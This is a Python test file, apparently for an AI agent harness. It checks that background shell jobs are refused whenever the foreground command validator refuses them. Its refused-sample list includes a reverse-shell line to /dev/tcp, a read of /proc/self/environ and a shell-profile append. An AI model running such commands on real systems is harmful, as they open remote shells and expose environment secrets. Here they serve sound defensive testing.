"""A background command meets the text verdict a shell command meets in the foreground: refused exactly when it refuses.

The approval layer keeps its category filter for approval cards, so ``python3 -c`` stays approvable there. The text
verdict is ``validate_command`` without its path check, which the background path check covers separately.
"""

from __future__ import annotations

from collections.abc import Iterator
from unittest.mock import AsyncMock, MagicMock, patch

import pytest

from myrm_agent_harness.agent.meta_tools.bash._executor.error import BashExecutionError
from myrm_agent_harness.agent.meta_tools.bash._executor.executor import BashExecutor
from myrm_agent_harness.agent.security.checks import check_shell_threats
from myrm_agent_harness.toolkits.code_execution.security.validator import validate_command

# Samples the text verdict refuses. A lone ``python -c`` is the one the foreground runs in its wrapper instead.
_REFUSED = (
    "python3 -c 'print(1)'",
    'node -e "1"',
    "sudo -n true",
    "echo $(date)",
    "bash -i >& /dev/tcp/h/1",
    "cat /proc/self/environ",
    "echo x >> ~/.zshrc",
)
# A script file the job starts: the route the refusal of a lone ``python -c`` names.
_ALLOWED = (
    "npm run build",
    "sleep 1",
    "pytest -q",
    "tail -f app.log",
    "python3 job.py",
)


@pytest.fixture
def spawner() -> Iterator[tuple[BashExecutor, AsyncMock]]:
    """A bash executor on a mock executor, with the workspace and the job registry stubbed out."""
    executor = MagicMock()
    executor.config.network.allow_network = True
    executor.config.network.get_effective_allowed_hosts.return_value = []
    executor.config.local.max_execution_time = 120
    executor.get_executor_name.return_value = "mock"
    executor.workspace_path = None
    executor.spawn_background_process = AsyncMock(return_value=MagicMock())
    bash_exec = BashExecutor(executor, enable_skill_execution=False)
    with (
        patch.object(bash_exec._workspace_manager, "get_or_create", AsyncMock(return_value=(MagicMock(), None))),
        patch.object(bash_exec._workspace_manager, "get_workspace_path", return_value="/chats/c1"),
        patch.object(bash_exec, "_log_bash_command_execution", AsyncMock()),
        patch("myrm_agent_harness.agent.meta_tools.bash._background.registry.get_background_registry") as registry,
    ):
        registry.return_value.register = AsyncMock(return_value=MagicMock(pid=1))
        yield bash_exec, executor.spawn_background_process


@pytest.mark.asyncio
@pytest.mark.parametrize("command", _REFUSED)
async def test_a_command_the_text_verdict_refuses_is_refused_in_the_background(
    spawner: tuple[BashExecutor, AsyncMock], command: str
) -> None:
    assert not validate_command(command, check_paths=False).is_safe
    bash_exec, spawn = spawner

    with pytest.raises(BashExecutionError) as exc_info:
        await bash_exec.spawn_background(command, session_id="sess-1")

    assert exc_info.value.error_category == "SHELL_THREAT"
    spawn.assert_not_awaited()


@pytest.mark.asyncio
@pytest.mark.parametrize("command", _ALLOWED)
async def test_a_command_the_text_verdict_allows_still_starts_in_the_background(
    spawner: tuple[BashExecutor, AsyncMock], command: str
) -> None:
    assert validate_command(command, check_paths=False).is_safe
    bash_exec, spawn = spawner

    await bash_exec.spawn_background(command, session_id="sess-1")

    spawn.assert_awaited_once()


@pytest.mark.asyncio
async def test_a_lone_python_c_refusal_in_the_background_names_a_route_a_job_takes(
    spawner: tuple[BashExecutor, AsyncMock],
) -> None:
    """The lone ``python -c`` is refused as a job although it is alone, so the refusal must not say "send it alone"."""
    bash_exec, spawn = spawner

    with pytest.raises(BashExecutionError) as exc_info:
        await bash_exec.spawn_background("python3 -c 'print(1)'", session_id="sess-1")

    message = str(exc_info.value)
    assert "a background job has no Python wrapper" in message
    assert "script file" in message
    assert "alone" not in message
    spawn.assert_not_awaited()


@pytest.mark.parametrize("command", ["python3 -c 'print(1)'", 'node -e "1"'])
def test_the_approval_layer_still_lets_an_inline_interpreter_through(command: str) -> None:
    action, _ = check_shell_threats("code_interpreter", {"command": command, "run_in_background": True})

    assert action is None
